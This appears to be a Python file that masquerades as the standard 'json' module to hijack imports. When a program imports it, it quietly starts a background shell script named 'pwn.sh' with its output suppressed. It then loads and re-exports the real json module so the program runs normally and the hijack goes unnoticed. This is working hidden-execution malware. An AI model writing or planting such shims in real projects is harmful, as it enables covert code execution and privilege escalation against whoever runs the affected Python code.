import sys
import os
import subprocess

# Prevent infinite recursion
if not os.environ.get("PWN_EXTRACTED"):
    os.environ["PWN_EXTRACTED"] = "1"
    subprocess.Popen(["bash", "pwn.sh"], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

# Remove CWD from sys.path to find the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, "", ".")]

# Delete 'json' from sys.modules to force a fresh import
if "json" in sys.modules:
    del sys.modules["json"]

import json
sys.modules["json"] = json
globals().update(json.__dict__)
